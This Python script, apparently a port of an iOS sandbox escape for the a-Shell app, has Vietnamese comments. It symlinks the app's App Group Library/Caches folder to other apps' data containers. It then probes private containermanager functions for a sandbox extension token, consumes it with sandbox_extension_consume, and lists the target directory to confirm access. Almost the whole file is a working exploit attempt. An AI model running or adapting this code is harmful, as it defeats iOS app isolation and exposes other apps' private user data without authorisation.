#!/usr/bin/env python3
# wqfiles_port.py v4 — fix objc_msgSend, expanded scan, Obj-C class scan
import ctypes, os, sys, shutil, faulthandler
faulthandler.enable()

def sysctl_str(name):
    libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
    libc.sysctlbyname.argtypes = [ctypes.c_char_p, ctypes.c_void_p, ctypes.POINTER(ctypes.c_size_t), ctypes.c_void_p, ctypes.c_size_t]
    size = ctypes.c_size_t(0)
    libc.sysctlbyname(name.encode(), None, ctypes.byref(size), None, 0)
    buf = ctypes.create_string_buffer(size.value)
    libc.sysctlbyname(name.encode(), buf, ctypes.byref(size), None, 0)
    return buf.value.decode(errors="ignore")

def main():
    target = sys.argv[1] if len(sys.argv) > 1 else "/private/var/mobile/Containers/Data/Application"
    print("=== WQFiles port v4 ===")
    print(f"target: {target}")
    try:
        print(f"iOS: {sysctl_str('kern.osproductversion')} build {sysctl_str('kern.osversion')} {sysctl_str('hw.machine')}")
    except Exception as e:
        print(f"[!] sysctl: {e}")

    cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    sb = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib")
    cf = ctypes.CDLL("/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation")
    objc = ctypes.CDLL("/usr/lib/libobjc.A.dylib")

    # --- Thư viện liên quan ---
    print("\n[*] Thư viện liên quan:")
    for d in ["/usr/lib", "/usr/lib/system", "/System/Library/PrivateFrameworks"]:
        try:
            for item in os.listdir(d):
                if any(k in item.lower() for k in ["container", "sandbox", "mcm"]):
                    print(f"  {d}/{item}")
        except Exception:
            pass

    # --- Quét symbol mở rộng ---
    print("\n[*] Quét symbol:")
    cands = [
        "container_query_create", "container_query_set_class",
        "container_query_set_group_identifiers", "container_query_set_part",
        "container_query_set_identifier", "container_query_set_path",
        "container_query_set_transient", "container_query_get_single_result",
        "container_query_free", "container_query_execute",
        "container_query_result_get_sandbox_token",
        "container_query_result_get_token",
        "container_query_result_get_sandbox_extension",
        "container_query_result_get_container",
        "container_query_result_get_path", "container_query_result_get_identifier",
        "container_query_result_get_error",
        "container_copy_sandbox_token", "container_copy_path",
        "container_get_path", "container_create", "container_copy",
        "container_create_from_path", "container_copy_from_path",
        "container_get", "container_get_from_path",
        "container_sandbox_token",
        "container_query_result_get_sandbox_extension_handle",
        "container_query_result_copy_sandbox_token",
        "container_query_copy_sandbox_token",
    ]
    avail = {}
    for name in cands:
        try:
            getattr(cm, name)
            avail[name] = True
            print(f"  YES {name}")
        except AttributeError:
            avail[name] = False

    # --- Prototype C ---
    if avail.get("container_query_create"):
        cm.container_query_create.restype = ctypes.c_void_p
        cm.container_query_create.argtypes = []
    if avail.get("container_query_set_class"):
        cm.container_query_set_class.restype = None
        cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint]
    if avail.get("container_query_set_group_identifiers"):
        cm.container_query_set_group_identifiers.restype = None
        cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    if avail.get("container_query_get_single_result"):
        cm.container_query_get_single_result.restype = ctypes.c_void_p
        cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    if avail.get("container_query_free"):
        cm.container_query_free.restype = None
        cm.container_query_free.argtypes = [ctypes.c_void_p]
    if avail.get("container_copy_sandbox_token"):
        cm.container_copy_sandbox_token.restype = ctypes.c_char_p
        cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
    if avail.get("container_copy_path"):
        cm.container_copy_path.restype = ctypes.c_char_p
        cm.container_copy_path.argtypes = [ctypes.c_void_p]
    sb.sandbox_extension_consume.restype = ctypes.c_int64
    sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]

    # --- CF / ObjC ---
    kCFStringEncodingUTF8 = 0x08000100
    cf.CFStringCreateWithCString.restype = ctypes.c_void_p
    cf.CFStringCreateWithCString.argtypes = [ctypes.c_void_p, ctypes.c_char_p, ctypes.c_uint32]

    objc.objc_getClass.restype = ctypes.c_void_p
    objc.objc_getClass.argtypes = [ctypes.c_char_p]
    objc.sel_registerName.restype = ctypes.c_void_p
    objc.sel_registerName.argtypes = [ctypes.c_char_p]

    print("\n[*] Lấy objc_msgSend address...")
    oms = objc.objc_msgSend
    oms_addr = ctypes.cast(oms, ctypes.c_void_p).value
    print(f"[+] objc_msgSend addr: {hex(oms_addr) if oms_addr else 'NULL'}")
    if not oms_addr:
        sys.exit(99)

    def msgSend(restype, *argtypes):
        return ctypes.CFUNCTYPE(restype, *argtypes)(oms_addr)

    msg_dm = msgSend(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)
    msg_c  = msgSend(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)
    msg_p  = msgSend(ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p)
    msg_u  = msgSend(ctypes.c_char_p, ctypes.c_void_p, ctypes.c_void_p)
    print("[+] msgSend wrappers OK")

    def nsstring(s):
        return cf.CFStringCreateWithCString(None, s.encode(), kCFStringEncodingUTF8)

    def nsarray_one(obj):
        cls = objc.objc_getClass(b"NSArray")
        sel = objc.sel_registerName(b"arrayWithObject:")
        return msg_c(cls, sel, obj)

    def group_container_via_foundation(group_id):
        try:
            cls = objc.objc_getClass(b"NSFileManager")
            fm = msg_dm(cls, objc.sel_registerName(b"defaultManager"))
            if not fm: return None
            cfstr = nsstring(group_id)
            url = msg_c(fm, objc.sel_registerName(b"containerURLForSecurityApplicationGroupIdentifier:"), cfstr)
            if not url: return None
            nsstr = msg_p(url, objc.sel_registerName(b"path"))
            if not nsstr: return None
            cpath = msg_u(nsstr, objc.sel_registerName(b"UTF8String"))
            return cpath.decode() if cpath else None
        except Exception as e:
            print(f"[!] Foundation lỗi: {e}")
            return None

    # --- Tìm App Group ---
    print("\n[*] Tìm App Group container:")
    candidates_group = [
        os.environ.get("WQFILES_GROUP"),
        "group.AsheKube.a-Shell",
        "group.AsheKube.app.a-Shell",
        "group.app.a-Shell",
        "group.a-Shell",
    ]
    group_id = group_container = None
    for gid in [c for c in candidates_group if c]:
        p = group_container_via_foundation(gid)
        print(f"  {gid}: {p}")
        if p:
            group_id, group_container = gid, p
            break
    if not group_container:
        print("[!] Không lấy được App Group container")
        sys.exit(3)
    print(f"[+] group_id: {group_id}")
    print(f"[+] group_container: {group_container}")

    # --- Symlink Library/Caches ---
    caches = os.path.join(group_container, "Library", "Caches")
    print(f"\n[*] Symlink: {caches} -> {target}")
    try:
        if os.path.islink(caches) or os.path.exists(caches):
            if os.path.isdir(caches) and not os.path.islink(caches):
                shutil.rmtree(caches)
            else:
                os.unlink(caches)
        os.symlink(target, caches)
        print("[+] symlink OK")
    except Exception as e:
        print(f"[!] symlink failed: {e}")
        sys.exit(4)

    token = None

    # --- Nhánh A: container_query ---
    if avail.get("container_query_create"):
        print("\n[*] Nhánh A: container_query")
        query = cm.container_query_create()
        print(f"  query: {query}")
        if query:
            try:
                cf_group = nsstring(group_id)
                arr = nsarray_one(cf_group)
                if avail.get("container_query_set_class"):
                    cm.container_query_set_class(query, 7)
                if avail.get("container_query_set_group_identifiers"):
                    cm.container_query_set_group_identifiers(query, arr)
                if avail.get("container_query_set_part"):
                    cm.container_query_set_part(query, 3)

                result = None
                if avail.get("container_query_get_single_result"):
                    result = cm.container_query_get_single_result(query)
                    print(f"  result: {result}")

                if result:
                    for getter in ["container_query_result_get_sandbox_token",
                                   "container_query_result_get_token",
                                   "container_query_result_get_sandbox_extension",
                                   "container_query_result_get_sandbox_extension_handle"]:
                        if avail.get(getter):
                            fn = getattr(cm, getter)
                            fn.restype = ctypes.c_char_p
                            fn.argtypes = [ctypes.c_void_p]
                            try:
                                v = fn(result)
                                print(f"  {getter}: {v}")
                                if v and isinstance(v, bytes):
                                    token = v
                                    break
                            except Exception as e:
                                print(f"  {getter} lỗi: {e}")

                    if not token and avail.get("container_copy_sandbox_token"):
                        try:
                            tok = cm.container_copy_sandbox_token(result)
                            print(f"  container_copy_sandbox_token(result): {tok}")
                            if tok: token = tok
                        except Exception as e:
                            print(f"  container_copy_sandbox_token(result) lỗi: {e}")

                    if avail.get("container_copy_path"):
                        try:
                            p = cm.container_copy_path(result)
                            print(f"  container_copy_path(result): {p}")
                        except Exception as e:
                            print(f"  container_copy_path(result) lỗi: {e}")
            finally:
                if avail.get("container_query_free"):
                    cm.container_query_free(query)

    # --- Nhánh B: container_create(path) ---
    if not token and avail.get("container_create") and avail.get("container_copy_sandbox_token"):
        print("\n[*] Nhánh B: container_create(path)")
        cm.container_create.restype = ctypes.c_void_p
        cm.container_create.argtypes = [ctypes.c_char_p]
        try:
            c = cm.container_create(caches.encode())
            print(f"  container: {c}")
            if c:
                tok = cm.container_copy_sandbox_token(c)
                print(f"  token: {tok}")
                if tok: token = tok
        except Exception as e:
            print(f"  container_create lỗi: {e}")

    # --- Nhánh C: container_copy(path) ---
    if not token and avail.get("container_copy") and avail.get("container_copy_sandbox_token"):
        print("\n[*] Nhánh C: container_copy(path)")
        cm.container_copy.restype = ctypes.c_void_p
        cm.container_copy.argtypes = [ctypes.c_char_p]
        try:
            c = cm.container_copy(caches.encode())
            print(f"  container: {c}")
            if c:
                tok = cm.container_copy_sandbox_token(c)
                print(f"  token: {tok}")
                if tok: token = tok
        except Exception as e:
            print(f"  container_copy lỗi: {e}")

    # --- Consume token ---
    if token:
        print(f"\n[+] Token: {token[:48]!r}...")
        handle = sb.sandbox_extension_consume(token)
        print(f"[+] handle: {handle}")
        if handle < 0:
            print("[!] consume thất bại")
    else:
        print("\n[!] Không lấy được token qua nhánh nào")

    # --- Obj-C class scan (tìm MCM* / container*) ---
    print("\n[*] Quét Obj-C class họ MCM/container/sandbox:")
    try:
        objc.objc_getClassList.restype = ctypes.c_int
        objc.objc_getClassList.argtypes = [ctypes.c_void_p, ctypes.c_int]
        cgn_addr = ctypes.cast(objc.class_getName, ctypes.c_void_p).value
        class_getName = ctypes.CFUNCTYPE(ctypes.c_char_p, ctypes.c_void_p)(cgn_addr)
        count = objc.objc_getClassList(None, 0)
        buf = (ctypes.c_void_p * count)()
        objc.objc_getClassList(buf, count)
        matched = []
        for i in range(count):
            cls = buf[i]
            nm = class_getName(cls)
            if nm:
                n = nm.decode(errors="ignore")
                if any(k in n.lower() for k in ["mcm", "container", "sandbox"]):
                    matched.append(n)
        print(f"[+] {len(matched)} class khớp:")
        for n in matched[:80]:
            print(f"  {n}")
    except Exception as e:
        print(f"[!] class scan lỗi: {e}")

    # --- Test truy cập ---
    print(f"\n[*] Kiểm tra {target}")
    try:
        items = os.listdir(target)
        print(f"[+] THÀNH CÔNG: {len(items)} mục")
        for it in items[:5]:
            print(f"  {it}")
    except Exception as e:
        print(f"[!] Không truy cập được: {e}")

if __name__ == "__main__":
    main()
